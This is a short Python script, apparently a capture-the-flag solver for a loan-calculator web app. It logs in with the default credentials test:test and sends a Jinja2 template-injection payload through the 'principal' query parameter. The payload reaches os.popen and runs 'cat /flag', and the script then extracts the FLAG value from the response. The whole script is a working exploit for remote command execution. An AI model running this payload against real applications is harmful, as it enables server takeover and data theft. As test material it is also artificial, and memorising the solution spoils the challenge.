import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
# default creds test:test
op.open(base + '/login', urllib.parse.urlencode({'username': 'test', 'password': 'test'}).encode()).read()
# Jinja2 SSTI: 'principal' is concatenated into the template source
payload = "{{ lipsum.__globals__['os'].popen('cat /flag').read() }}"
q = urllib.parse.urlencode({'principal': payload, 'payment': '1', 'term': '1'})
body = op.open(base + '/total_loan_payments?' + q).read().decode(errors='replace')
m = re.search(r'FLAG\{[^}]+\}', body)
if m:
    print(m.group(0)); sys.exit(0)
sys.exit(1)
